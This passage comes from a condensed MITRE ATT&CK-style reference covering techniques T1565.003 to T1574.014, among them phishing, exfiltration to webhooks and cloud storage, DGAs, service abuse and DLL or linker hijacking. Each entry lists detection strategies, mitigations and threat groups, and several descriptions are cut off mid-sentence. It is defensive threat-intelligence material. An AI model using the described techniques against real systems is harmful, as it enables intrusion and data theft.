Mitigations: Encrypt Sensitive Information
Used by: APT38

### T1565.003 Runtime Data Manipulation
Tactics: impact. Platforms: Linux, macOS, Windows.
Adversaries may modify systems in order to manipulate the data as it is accessed and displayed to an end user, thus threatening the integrity of the data. By manipulating runtime data, adversaries may attempt to affect a business process, organizational understanding, and decision making. Adversaries may alter application binaries used to display data in order to cause runtime manipulations. Adversaries may also conduct Change Default File Association and Masquerading to cause a similar effect. The type of modification and the impact it will have depends on the target application and process as well as the goals and objectives of the adversary. For complex systems, an adversary would likely 
Detection: Detection Strategy for Runtime Data Manipulation. - Monitor for runtime data manipulations by detecting suspicious modification of application binaries, API hooking, or unexpected behavior from processes responsible for rendering or displaying data. Correlate registry edits, process creation
Mitigations: Network Segmentation; Restrict File and Directory Permissions
Used by: APT38

### T1566 Phishing
Tactics: initial-access. Platforms: Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may send phishing messages to gain access to victim systems. All forms of phishing are electronically delivered social engineering. Phishing can be targeted, known as spearphishing. In spearphishing, a specific individual, company, or industry will be targeted by the adversary. More generally, adversaries can conduct non-targeted phishing, such as in mass malware spam campaigns. Adversaries may send victims emails containing malicious attachments or links, typically to execute malicious code on victim systems. Phishing may also be conducted via third-party services (like social media platforms) or delivered via calendar invites. Phishing may also involve social engineering techni
Detection: Detection Strategy for Phishing across platforms. - Unusual inbound email activity where attachments or embedded URLs are delivered to users followed by execution of new processes or suspicious document behavior. Detection involves correlating email metadata, file creation, and network activ
Mitigations: Audit; Network Intrusion Prevention; Software Configuration; Restrict Web-Based Content; Antivirus/Antimalware
Used by: AppleJeus, Axiom, GOLD SOUTHFIELD, INC Ransom, Kimsuky, MuddyWater

### T1566.001 Spearphishing Attachment
Tactics: initial-access. Platforms: Linux, macOS, Windows.
Adversaries may send spearphishing emails with a malicious attachment in an attempt to gain access to victim systems. Spearphishing attachment is a specific variant of spearphishing. Spearphishing attachment is different from other forms of spearphishing in that it employs the use of malware attached to an email. All forms of spearphishing are electronically delivered social engineering targeted at a specific individual, company, or industry. In this scenario, adversaries attach a file to the spearphishing email and usually rely upon User Execution to gain execution. Spearphishing may also involve social engineering techniques, such as posing as a trusted source. There are many options for t
Detection: Detection Strategy for Spearphishing Attachment across OS Platforms - Detection of spearphishing attachments by correlating suspicious email delivery with subsequent file creation and abnormal process execution (e.g., Office spawning PowerShell or CMD). Behavior chain includes inbound email metadata → attachm
Mitigations: Antivirus/Antimalware; User Account Management; Audit; Network Intrusion Prevention; Software Configuration
Used by: APT-C-36, APT1, APT12, APT19, APT28, APT29

### T1566.002 Spearphishing Link
Tactics: initial-access. Platforms: Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may send spearphishing emails with a malicious link in an attempt to gain access to victim systems. Spearphishing with a link is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of links to download malware contained in email, instead of attaching malicious files to the email itself, to avoid defenses that may inspect email attachments. Spearphishing may also involve social engineering techniques, such as posing as a trusted source. All forms of spearphishing are electronically delivered social engineering targeted at a specific individual, company, or industry. In this case, the malicious emails contain links. Gene
Detection: Detection Strategy for Spearphishing Links - Correlation of inbound emails with embedded links followed by user-driven browser navigation to suspicious or obfuscated domains. Detection chain includes malicious URL in email → user click recorded in Office logs → browser process spawnin
Mitigations: Software Configuration; Restrict Web-Based Content; Audit; User Account Management; User Training
Used by: APT-C-36, APT1, APT29, APT3, APT32, APT33

### T1566.003 Spearphishing via Service
Tactics: initial-access. Platforms: Linux, macOS, Windows.
Adversaries may send spearphishing messages via third-party services in an attempt to gain access to victim systems. Spearphishing via service is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of third party services rather than directly via enterprise email channels. All forms of spearphishing are electronically delivered social engineering targeted at a specific individual, company, or industry. In this scenario, adversaries send messages through various social media services, personal webmail, and other non-enterprise controlled services. These services are more likely to have a less-strict security policy than an enterpri
Detection: Detection Strategy for Spearphishing via a Service across OS Platforms - Inbound spearphishing attempts delivered via third-party services (e.g., Gmail, LinkedIn messages) leading to malicious file downloads or browser-initiated script execution. Defender view includes correlation of external service logins, une
Mitigations: User Training; User Account Management; Antivirus/Antimalware; Restrict Web-Based Content; Audit
Used by: APT29, APT38, Ajax Security Team, CURIUM, Contagious Interview, Dark Caracal

### T1566.004 Spearphishing Voice
Tactics: initial-access. Platforms: Linux, macOS, Windows, Identity Provider.
Adversaries may use voice communications to ultimately gain access to victim systems. Spearphishing voice is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of manipulating a user into providing access to systems through a phone call or other forms of voice communications. Spearphishing frequently involves social engineering techniques, such as posing as a trusted source (ex: Impersonation) and/or creating a sense of urgency or alarm for the recipient. All forms of phishing are electronically delivered social engineering. In this scenario, adversaries are not directly sending malware to a victim vice relying on User Execution 
Detection: Detection Strategy for Spearphishing Voice across OS platforms - Monitor call log records from corporate devices for unusual or unauthorized numbers, especially repeated calls to/from known malicious phone numbers. Correlate with subsequent system events (e.g., browser navigation, remote management tool 
Mitigations: User Training
Used by: Storm-1811

### T1567 Exfiltration Over Web Service
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may use an existing, legitimate external Web service to exfiltrate data rather than their primary command and control channel. Popular Web services acting as an exfiltration mechanism may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to compromise. Firewall rules may also already exist to permit traffic to these services. Web service providers also commonly use SSL/TLS encryption, giving adversaries an added level of protection.
Detection: Detection Strategy for Exfiltration Over Web Service - Processes that normally do not initiate network communications suddenly making outbound HTTPS connections with high outbound-to-inbound data ratios. Defender view: correlation between process creation logs (e.g., Word, Excel, PowerShell) an
Mitigations: Restrict Web-Based Content; Data Loss Prevention
Used by: APT28, APT38, BlackByte, Contagious Interview, Magic Hound, ShinyHunters

### T1567.001 Exfiltration to Code Repository
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may exfiltrate data to a code repository rather than over their primary command and control channel. Code repositories are often accessible via an API (ex: https://api.github.com). Access to these APIs is often over HTTPS, which gives the adversary an additional level of protection. Exfiltration to a code repository can also provide a significant amount of cover to the adversary if it is a popular service already used by hosts within the network.
Detection: Detection Strategy for Exfiltration to Code Repository - Processes such as PowerShell, Git, or curl initiating outbound HTTPS POST requests to known code repository APIs (e.g., github.com, gitlab.com) immediately following large file reads. Defender view: correlation between file access of sensit
Mitigations: Restrict Web-Based Content

### T1567.002 Exfiltration to Cloud Storage
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may exfiltrate data to a cloud storage service rather than over their primary command and control channel. Cloud storage services allow for the storage, edit, and retrieval of data from a remote cloud storage server over the Internet. Examples of cloud storage services include Dropbox and Google Docs. Exfiltration to these cloud storage services can provide a significant amount of cover to the adversary if hosts within the network are already communicating with the service.
Detection: Detection Strategy for Exfiltration to Cloud Storage - Unusual processes (e.g., powershell.exe, excel.exe) accessing large local files and subsequently initiating HTTPS POST requests to domains associated with cloud storage services (e.g., dropbox.com, drive.google.com, box.com). Defender persp
Mitigations: Restrict Web-Based Content
Used by: Akira, Chimera, Cinnamon Tempest, Confucius, Contagious Interview, Earth Lusca

### T1567.003 Exfiltration to Text Storage Sites
Tactics: exfiltration. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may exfiltrate data to text storage sites instead of their primary command and control channel. Text storage sites, such as `pastebin[.]com`, are commonly used by developers to share code and other information. Text storage sites are often used to host malicious code for C2 communication (e.g., Stage Capabilities), but adversaries may also use these sites to exfiltrate collected data. Furthermore, paid features and encryption options may allow adversaries to conceal and store data more securely. **Note:** This is distinct from Exfiltration to Code Repository, which highlights access to code repositories via APIs.
Detection: Detection Strategy for Exfiltration to Text Storage Sites - Unexpected processes (e.g., powershell.exe, wscript.exe, office apps) initiating HTTP POST/PUT requests to text storage domains like pastebin.com or hastebin.com, particularly when preceded by file access in sensitive directories. Defender 
Mitigations: Restrict Web-Based Content

### T1567.004 Exfiltration Over Webhook
Tactics: exfiltration. Platforms: ESXi, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may exfiltrate data to a webhook endpoint rather than over their primary command and control channel. Webhooks are simple mechanisms for allowing a server to push data over HTTP/S to a client without the need for the client to continuously poll the server. Many public and commercial services, such as Discord, Slack, and `webhook.site`, support the creation of webhook endpoints that can be used by other services, such as Github, Jira, or Trello. When changes happen in the linked services (such as pushing a repository update or modifying a ticket), these services will automatically post the data to the webhook endpoint for use by the consuming application. Adversaries may link an a
Detection: Detection Strategy for Exfiltration Over Webhook - Unusual processes (e.g., powershell.exe, wscript.exe, mshta.exe) posting data to webhook endpoints (Discord, Slack, webhook.site) using HTTP POST/PUT requests. Defender perspective: suspicious process lineage followed by outbound HTTPS traf
Mitigations: Data Loss Prevention

### T1568 Dynamic Resolution
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may dynamically establish connections to command and control infrastructure to evade common detections and remediations. This may be achieved by using malware that shares a common algorithm with the infrastructure the adversary uses to receive the malware's communications. These calculations can be used to dynamically adjust parameters such as the domain name, IP address, or port number the malware uses for command and control. Adversaries may use dynamic resolution for the purpose of Fallback Channels. When contact is lost with the primary command and control server malware may employ dynamic resolution as a means to reestablishing command and control.
Detection: Detection Strategy for Dynamic Resolution across OS Platforms - Correlate high-frequency or anomalous DNS query activity with processes that do not normally generate network requests (e.g., Office apps, system utilities). Detect pseudo-random or high-entropy domain lookups indicative of domain generatio
Mitigations: Network Intrusion Prevention; Restrict Web-Based Content
Used by: APT-C-36, APT29, BITTER, Gamaredon Group, Kimsuky, RedEcho

### T1568.001 Fast Flux DNS
Tactics: command-and-control. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may use Fast Flux DNS to hide a command and control channel behind an array of rapidly changing IP addresses linked to a single domain resolution. This technique uses a fully qualified domain name, with multiple IP addresses assigned to it which are swapped with high frequency, using a combination of round robin IP addressing and short Time-To-Live (TTL) for a DNS resource record. The simplest, "single-flux" method, involves registering and de-registering an address as part of the DNS A (address) record list for a single DNS name. These registrations have a five-minute average lifespan, resulting in a constant shuffle of IP address resolution. In contrast, the "double-flux" metho
Detection: Detection Strategy for Dynamic Resolution using Fast Flux DNS - Identify repeated DNS resolutions where the same domain name returns multiple IPs in short succession, combined with low TTL values and high query volume from unusual processes. Correlate with process lineage (e.g., Office apps spawning abn
Used by: Gamaredon Group, TA505, menuPass

### T1568.002 Domain Generation Algorithms
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may make use of Domain Generation Algorithms (DGAs) to dynamically identify a destination domain for command and control traffic rather than relying on a list of static IP addresses or domains. This has the advantage of making it much harder for defenders to block, track, or take over the command and control channel, as there potentially could be thousands of domains that malware can check for instructions. DGAs can take the form of apparently random or “gibberish” strings (ex: istgmxdejdnxuyla.ru) when they construct domain names by generating each letter. Alternatively, some DGAs employ whole words as the unit by concatenating words together instead of letters (ex: cityjulydish
Detection: Detection Strategy for Dynamic Resolution using Domain Generation Algorithms. - Correlate DNS queries that generate domains with high entropy or gibberish patterns, combined with short-lived connections from unusual processes. Monitor Sysmon DNS events and Windows Security logs for abnormal query rates and failed looku
Mitigations: Network Intrusion Prevention; Restrict Web-Based Content
Used by: APT41, TA551

### T1568.003 DNS Calculation
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may perform calculations on addresses returned in DNS results to determine which port and IP address to use for command and control, rather than relying on a predetermined port number or the actual returned IP address. An IP and/or port number calculation can be used to bypass egress filtering on a C2 channel. One implementation of DNS Calculation is to take the first three octets of an IP address in a DNS response and use those values to calculate the port for command and control traffic.
Detection: Detection Strategy for Dynamic Resolution through DNS Calculation - Monitor DNS query results where subsequent connections use derived or unusual port numbers not explicitly resolved, especially when tied to suspicious processes. Correlate Sysmon DNS logs (Event ID 22) with process creation and socket activ
Used by: APT12

### T1569 System Services
Tactics: execution. Platforms: Windows, macOS, Linux.
Adversaries may abuse system services or daemons to execute commands or programs. Adversaries can execute malicious content by interacting with or creating services either locally or remotely. Many services are set to run at boot, which can aid in achieving persistence (Create or Modify System Process), but adversaries can also abuse services for one-time or temporary execution.
Detection: Detection Strategy for System Services across OS platforms. - Monitor for abnormal creation or modification of Windows services (e.g., via sc.exe, PowerShell, or API calls) that load non-standard executables. Correlate registry changes in service keys with service creation events and process execution
Mitigations: Privileged Account Management; User Account Management; Behavior Prevention on Endpoint; Restrict File and Directory Permissions
Used by: Salt Typhoon

### T1569.001 Launchctl
Tactics: execution. Platforms: macOS.
Adversaries may abuse launchctl to execute commands or programs. Launchctl interfaces with launchd, the service management framework for macOS. Launchctl supports taking subcommands on the command-line, interactively, or even redirected from standard input. Adversaries use launchctl to execute commands and programs as Launch Agents or Launch Daemons. Common subcommands include: `launchctl load`,`launchctl unload`, and `launchctl start`. Adversaries can use scripts or manually run the commands `launchctl load -w "%s/Library/LaunchAgents/%s"` or `/bin/launchctl load` to execute Launch Agents or Launch Daemons.
Detection: Detection Strategy for System Services: Launchctl - Abuse of launchctl to execute or manage Launch Agents and Daemons. Defender perspective: correlation of suspicious plist file creation or modification in LaunchAgents/LaunchDaemons directories with subsequent execution of the launchctl comm
Mitigations: User Account Management

### T1569.002 Service Execution
Tactics: execution. Platforms: Windows.
Adversaries may abuse the Windows service control manager to execute malicious commands or payloads. The Windows service control manager (`services.exe`) is an interface to manage and manipulate services. The service control manager is accessible to users via GUI components as well as system utilities such as `sc.exe` and Net. PsExec can also be used to execute commands or payloads via a temporary Windows service created through the service control manager API. Tools such as PsExec and `sc.exe` can accept remote servers as arguments and may be used to conduct remote execution. Adversaries may leverage these mechanisms to execute malicious content. This can be done by either executing a new o
Detection: Detection Strategy for System Services Service Execution - Detection focuses on abnormal service executions initiated via service control manager APIs, sc.exe, net.exe, or PsExec creating temporary services. Defenders observe process creation of services.exe spawning non-standard binaries, registry
Mitigations: Privileged Account Management; Behavior Prevention on Endpoint; Restrict File and Directory Permissions
Used by: APT32, APT38, APT39, APT41, BlackByte, Blue Mockingbird

### T1569.003 Systemctl
Tactics: execution. Platforms: Linux.
Adversaries may abuse systemctl to execute commands or programs. Systemctl is the primary interface for systemd, the Linux init system and service manager. Typically invoked from a shell, Systemctl can also be integrated into scripts or applications. Adversaries may use systemctl to execute commands or programs as Systemd Services. Common subcommands include: `systemctl start`, `systemctl stop`, `systemctl enable`, `systemctl disable`, and `systemctl status`.
Detection: Detection Strategy for System Services: Systemctl - Abuse of systemctl to execute commands or manage systemd services. Defender perspective: correlate suspicious service creation or modification with execution of systemctl subcommands such as start, enable, or status. Detect cases where syst
Mitigations: User Account Management
Used by: TeamTNT

### T1570 Lateral Tool Transfer
Tactics: lateral-movement. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may transfer tools or other files between systems in a compromised environment. Once brought into the victim environment (i.e., Ingress Tool Transfer) files may then be copied from one system to another to stage adversary tools or other files over the course of an operation. Adversaries may copy files between internal victim systems to support lateral movement using inherent file sharing protocols such as file sharing over SMB/Windows Admin Shares to connected network shares or with authenticated connections via Remote Desktop Protocol. Files can also be transferred using native or otherwise present tools on the victim system, such as scp, rsync, curl, sftp, and ftp. In some case
Detection: Detection Strategy for Lateral Tool Transfer across OS platforms - Correlate suspicious file transfers over SMB or Admin$ shares with process creation events (e.g., cmd.exe, powershell.exe, certutil.exe) that do not align with normal administrative behavior. Detect remote file writes followed by execution 
Mitigations: Filter Network Traffic; Network Intrusion Prevention
Used by: APT32, APT41, Agrius, Aoqin Dragon, BlackByte, Chimera

### T1571 Non-Standard Port
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may communicate using a protocol and port pairing that are typically not associated (for example, HTTPS over port 8088 or port 587 as opposed to the traditional port 443). Adversaries may make changes to the standard port used by a protocol to bypass filtering or muddle analysis/parsing of network data. Adversaries may also make changes to victim systems to abuse non-standard ports. For example, Registry keys and other configuration settings can be used to modify protocol and port pairings.
Detection: Detection Strategy for Non-Standard Ports - Processes initiating outbound connections on uncommon ports or using protocols inconsistent with the assigned port. Correlating process creation with subsequent network connections reveals anomalies such as svchost.exe or Office application
Mitigations: Network Segmentation; Network Intrusion Prevention
Used by: APT-C-36, APT32, APT33, APT38, Contagious Interview, DarkVishnya

### T1572 Protocol Tunneling
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may tunnel network communications to and from a victim system within a separate protocol to avoid detection/network filtering and/or enable access to otherwise unreachable systems. Tunneling involves explicitly encapsulating a protocol within another. This behavior may conceal malicious traffic by blending in with existing traffic and/or provide an outer layer of encryption (similar to a VPN). Tunneling could also enable routing of network packets that would otherwise not reach their intended destination, such as SMB, RDP, or other traffic that would be filtered by network appliances or not routed over the Internet. There are various means to encapsulate a protocol within another
Detection: Detection Strategy for Protocol Tunneling accross OS platforms. - Processes such as plink.exe, ssh.exe, or netsh.exe establishing outbound network connections where traffic patterns show encapsulated protocols (e.g., RDP over SSH). Defender observations include anomalous process-to-network relationships, 
Mitigations: Filter Network Traffic; Network Intrusion Prevention
Used by: Chimera, Cinnamon Tempest, Cobalt Group, Ember Bear, FIN13, FIN6

### T1573 Encrypted Channel
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may employ an encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Despite the use of a secure algorithm, these implementations may be vulnerable to reverse engineering if secret keys are encoded and/or generated within malware samples/configuration files.
Detection: Detection Strategy for Encrypted Channel across OS Platforms - Processes that normally do not initiate network connections establishing outbound encrypted TLS/SSL sessions, especially with asymmetric traffic volumes (client sending more than receiving) or non-standard certificate chains. Defender obser
Mitigations: Network Intrusion Prevention; SSL/TLS Inspection
Used by: APT29, BITTER, Magic Hound, Tropic Trooper

### T1573.001 Symmetric Cryptography
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may employ a known symmetric encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Symmetric encryption algorithms use the same key for plaintext encryption and ciphertext decryption. Common symmetric encryption algorithms include AES, DES, 3DES, Blowfish, and RC4.
Detection: Detection Strategy for Encrypted Channel via Symmetric Cryptography across OS Platforms - Processes that typically do not perform cryptographic operations loading symmetric encryption libraries (e.g., bcryptprimitives.dll, aes.dll), then initiating outbound connections with high-entropy payloads. Defender correlates process crea
Mitigations: Network Intrusion Prevention
Used by: APT28, APT33, BRONZE BUTLER, Contagious Interview, Darkhotel, Higaisa

### T1573.002 Asymmetric Cryptography
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may employ a known asymmetric encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Asymmetric cryptography, also known as public key cryptography, uses a keypair per party: one public that can be freely distributed, and one private. Due to how the keys are generated, the sender encrypts data with the receiver’s public key and the receiver decrypts the data with their private key. This ensures that only the intended recipient can read the encrypted data. Common public key encryption algorithms include RSA and ElGamal. For efficiency, many protocols (including SSL/TLS) use symmetric cryptog
Detection: Detection Strategy for Encrypted Channel via Asymmetric Cryptography across OS Platforms - Processes not typically associated with encryption loading asymmetric crypto libraries (e.g., rsaenh.dll, crypt32.dll) and subsequently initiating outbound TLS/SSL connections with abnormal certificate chains or handshakes. Defender correla
Mitigations: Network Intrusion Prevention; SSL/TLS Inspection
Used by: APT42, Cobalt Group, FIN6, FIN8, Medusa Group, OilRig

### T1574 Hijack Execution Flow
Tactics: stealth, execution. Platforms: Linux, macOS, Windows.
Adversaries may execute their own malicious payloads by hijacking the way operating systems run programs. Hijacking execution flow can be for the purposes of persistence, since this hijacked execution may reoccur over time. Adversaries may also use these mechanisms to elevate privileges or evade defenses, such as application control or other restrictions on execution. There are many ways an adversary may hijack the flow of execution, including by manipulating how the operating system locates programs to be executed. How the operating system locates libraries to be used by a program can also be intercepted. Locations where the operating system looks for programs/resources, such as file direct
Detection: Detection Strategy for Hijack Execution Flow across OS platforms. - Unusual modifications to service binary paths, registry keys, or DLL load paths resulting in alternate execution flow. Defender observes registry key modifications, suspicious file writes into system directories, and processes loading libra
Mitigations: User Account Control; Behavior Prevention on Endpoint; Restrict Library Loading; Audit; Application Developer Guidance

### T1574.001 DLL
Tactics: stealth, execution. Platforms: Windows.
Adversaries may abuse dynamic-link library files (DLLs) in order to achieve persistence, escalate privileges, and evade defenses. DLLs are libraries that contain code and data that can be simultaneously utilized by multiple programs. While DLLs are not malicious by nature, they can be abused through mechanisms such as side-loading, hijacking search order, and phantom DLL hijacking. Specific ways DLLs are abused by adversaries include: ### DLL Sideloading Adversaries may execute their own malicious payloads by side-loading DLLs. Side-loading involves hijacking which DLL a program loads by planting and then invoking a legitimate application that executes their payload(s). Side-loading position
Detection: Detection Strategy for Hijack Execution Flow for DLLs - DLL hijacking behaviors including unexpected DLL loads from non-standard directories, replacement of DLLs, phantom DLL insertion, redirection file creation, and substitution of legitimate DLLs. Defender correlates file system modifications,
Mitigations: Execution Prevention; Restrict Library Loading; Update Software; Audit; Application Developer Guidance
Used by: APT-C-36, APT19, APT3, APT32, APT41, Aquatic Panda

### T1574.004 Dylib Hijacking
Tactics: stealth, execution. Platforms: macOS.
Adversaries may execute their own payloads by placing a malicious dynamic library (dylib) with an expected name in a path a victim application searches at runtime. The dynamic loader will try to find the dylibs based on the sequential order of the search paths. Paths to dylibs may be prefixed with `@rpath`, which allows developers to use relative paths to specify an array of search paths used at runtime based on the location of the executable. Additionally, if weak linking is used, such as the `LC_LOAD_WEAK_DYLIB` function, an application will still execute even if an expected dylib is not present. Weak linking enables developers to run an application on multiple macOS versions as new APIs a
Detection: Detection Strategy for Hijack Execution Flow: Dylib Hijacking - Detection focuses on adversaries placing or modifying malicious dylibs in locations searched by legitimate applications. From the defender’s perspective, observable patterns include unexpected creation or modification of dylib files in appl
Mitigations: Restrict File and Directory Permissions

### T1574.005 Executable Installer File Permissions Weakness
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking the binaries used by an installer. These processes may automatically execute specific binaries as part of their functionality or to perform other actions. If the permissions on the file system directory containing a target binary, or permissions on the binary itself, are improperly set, then the target binary may be overwritten with another binary using user-level permissions and executed by the original process. If the original process and thread are running under a higher permissions level, then the replaced binary will also execute under higher-level permissions, which could include SYSTEM. Another variation of this techniq
Detection: Detection Strategy for Hijack Execution Flow using Executable Installer File Permissions Weakness - Executables written or modified in installer directories (e.g., %TEMP% subdirectories or Program Files installer paths) followed by execution under elevated context. Defender observes abnormal file replacement activity, process creation by 
Mitigations: Audit; User Account Control; User Account Management
Used by: Mustang Panda

### T1574.006 Dynamic Linker Hijacking
Tactics: stealth, execution. Platforms: Linux, macOS.
Adversaries may execute their own malicious payloads by hijacking environment variables the dynamic linker uses to load shared libraries. During the execution preparation phase of a program, the dynamic linker loads specified absolute paths of shared libraries from various environment variables and files, such as `LD_PRELOAD` on Linux or `DYLD_INSERT_LIBRARIES` on macOS. Libraries specified in environment variables are loaded first, taking precedence over system libraries with the same function name. Each platform's linker uses an extensive list of environment variables at different points in execution. These variables are often used by developers to debug binaries without needing to recompi
Detection: Detection Strategy for Hijack Execution Flow: Dynamic Linker Hijacking - Detection focuses on identifying abuse of LD_PRELOAD and related linker variables. Defender perspective: monitor unexpected setting or modification of LD_PRELOAD in shell initialization scripts or environment exports, file creation of suspi
Mitigations: Operating System Configuration; Execution Prevention
Used by: APT41, Aquatic Panda, Rocke

### T1574.007 Path Interception by PATH Environment Variable
Tactics: stealth, execution. Platforms: Linux, macOS, Windows.
Adversaries may execute their own malicious payloads by hijacking environment variables used to load libraries. The PATH environment variable contains a list of directories (User and System) that the OS searches sequentially through in search of the binary that was called from a script or the command line. Adversaries can place a malicious program in an earlier entry in the list of directories stored in the PATH environment variable, resulting in the operating system executing the malicious binary rather than the legitimate binary when it searches sequentially through that PATH listing. For example, on Windows if an adversary places a malicious program named "net.exe" in `C:\example path`, w
Detection: Detection Strategy for Hijack Execution Flow using Path Interception by PATH Environment Variable. - Abnormal modification of the PATH environment variable or registry keys controlling system paths, combined with execution of binaries named after legitimate system tools from user-writable directories. Defender correlates registry modificat
Mitigations: Restrict File and Directory Permissions; Execution Prevention; Audit

### T1574.008 Path Interception by Search Order Hijacking
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking the search order used to load other programs. Because some programs do not call other programs using the full path, adversaries may place their own file in the directory where the calling program is located, causing the operating system to launch their malicious software at the request of the calling program. Search order hijacking occurs when an adversary abuses the order in which Windows searches for programs that are not given a path. Unlike DLL search order hijacking, the search order differs depending on the method that is used to execute the program. However, it is common for Windows to search in the directory of the ini
Detection: Detection Strategy for Hijack Execution Flow using Path Interception by Search Order Hijacking - Processes executing binaries named after legitimate system utilities (e.g., net.exe, findstr.exe, python.exe) from non-standard or application-specific directories, combined with file creation or modification events for such binaries. Defen
Mitigations: Execution Prevention; Restrict File and Directory Permissions; Audit

### T1574.009 Path Interception by Unquoted Path
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking vulnerable file path references. Adversaries can take advantage of paths that lack surrounding quotations by placing an executable in a higher level directory within the path, so that Windows will choose the adversary's executable to launch. Service paths and shortcut paths may also be vulnerable to path interception if the path has one or more spaces and is not surrounded by quotation marks (e.g., `C:\unsafe path with space\program.exe` vs. `"C:\safe path with space\program.exe"`). (stored in Windows Registry keys) An adversary can place an executable in a higher level directory of the path, and Windows will resolve that exec
Detection: Detection Strategy for Hijack Execution Flow through Path Interception by Unquoted Path - Unquoted service or shortcut paths that contain spaces and allow path interception by higher-level executables. Defender observes registry service configurations with unquoted paths, file creation of executables in parent directories of unq
Mitigations: Audit; Execution Prevention; Restrict File and Directory Permissions

### T1574.010 Services File Permissions Weakness
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking the binaries used by services. Adversaries may use flaws in the permissions of Windows services to replace the binary that is executed upon service start. These service processes may automatically execute specific binaries as part of their functionality or to perform other actions. If the permissions on the file system directory containing a target binary, or permissions on the binary itself are improperly set, then the target binary may be overwritten with another binary using user-level permissions and executed by the original process. If the original process and thread are running under a higher permissions level, then the 
Detection: Detection Strategy for Hijack Execution Flow through Services File Permissions Weakness. - Modification or replacement of service executables due to weak file or directory permissions. Defender observes file writes to service binary paths, unexpected modifications of executables associated with registered services, and subsequent
Mitigations: User Account Management; Audit; User Account Control

### T1574.011 Services Registry Permissions Weakness
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking the Registry entries used by services. Flaws in the permissions for Registry keys related to services can allow adversaries to redirect the originally specified executable to one they control, launching their own code when a service starts. Windows stores local service configuration information in the Registry under `HKLM\SYSTEM\CurrentControlSet\Services`. The information stored under a service's Registry keys can be manipulated to modify a service's execution parameters through tools such as the service controller, sc.exe, PowerShell, or Reg. Access to Registry keys is controlled through access control lists and user permiss
Detection: Detection Strategy for Hijack Execution Flow through Service Registry Premission Weakness. - Unauthorized modification of service-related registry keys such as ImagePath, FailureCommand, ServiceDll, or Performance/Parameters keys. Defender correlates registry modifications, anomalous service metadata changes, and subsequent service
Mitigations: Restrict Registry Permissions

### T1574.012 COR_PROFILER
Tactics: stealth, execution. Platforms: Windows.
Adversaries may leverage the COR_PROFILER environment variable to hijack the execution flow of programs that load the .NET CLR. The COR_PROFILER is a .NET Framework feature which allows developers to specify an unmanaged (or external of .NET) profiling DLL to be loaded into each .NET process that loads the Common Language Runtime (CLR). These profilers are designed to monitor, troubleshoot, and debug managed code executed by the .NET CLR. The COR_PROFILER environment variable can be set at various scopes (system, user, or process) resulting in different levels of influence. System and user-wide environment variable scopes are specified in the Registry, where a Component Object Model (COM) ob
Detection: Detection Strategy for Hijack Execution Flow using the Windows COR_PROFILER. - Modification of COR_PROFILER-related environment variables or Registry keys (COR_ENABLE_PROFILING, COR_PROFILER, COR_PROFILER_PATH), combined with anomalous .NET process creation or unmanaged DLL loads. Defender observes registry modificati
Mitigations: Restrict Registry Permissions; Execution Prevention; User Account Management
Used by: Blue Mockingbird

### T1574.013 KernelCallbackTable
Tactics: stealth, execution. Platforms: Windows.
Adversaries may abuse the `KernelCallbackTable` of a process to hijack its execution flow in order to run their own payloads. The `KernelCallbackTable` can be found in the Process Environment Block (PEB) and is initialized to an array of graphic functions available to a GUI process once `user32.dll` is loaded. An adversary may hijack the execution flow of a process using the `KernelCallbackTable` by replacing an original callback function with a malicious payload. Modifying callback functions can be achieved in various ways involving related behaviors such as Reflective Code Loading or Process Injection into another process. A pointer to the memory address of the `KernelCallbackTable` can be
Detection: Detection Strategy for Hijack Execution Flow through the KernelCallbackTable on Windows. - Unexpected modification of the KernelCallbackTable in a process’s PEB followed by invocation of modified callback functions (e.g., fnCOPYDATA) through Windows messages. Defender observes suspicious API call chains such as NtQueryInformation
Mitigations: Behavior Prevention on Endpoint
Used by: Lazarus Group

### T1574.014 AppDomainManager
Tactics: stealth, execution. Platforms: Windows.
Adversaries may execute their own malicious payloads by hijacking how the .NET `AppDomainManager` loads assemblies. The .NET framework uses the `AppDomainManager` class to create and manage one or more isolated runtime environments (called application domains) inside a process to host the execution of .NET applications. Assemblies (`.exe` or `.dll` binaries compiled to run as .NET code) may be loaded into an application domain as executable code. Known as "AppDomainManager injection," adversaries may execute arbitrary code by hijacking how .NET applications load assemblies. For example, malware may create a custom application domain inside a target process to load and execute an arbitrary as
Detection: Detection Strategy for Hijack Execution Flow through the AppDomainManager on Windows. - Detection focuses on unauthorized manipulation of .NET AppDomainManager behavior. Defenders may observe suspicious creation of new AppDomains within trusted processes, anomalous loading of assemblies via non-standard configuration files, or
Mitigations: Restrict File and Directory Permissions
Used by: NIMBUS MANTICORE

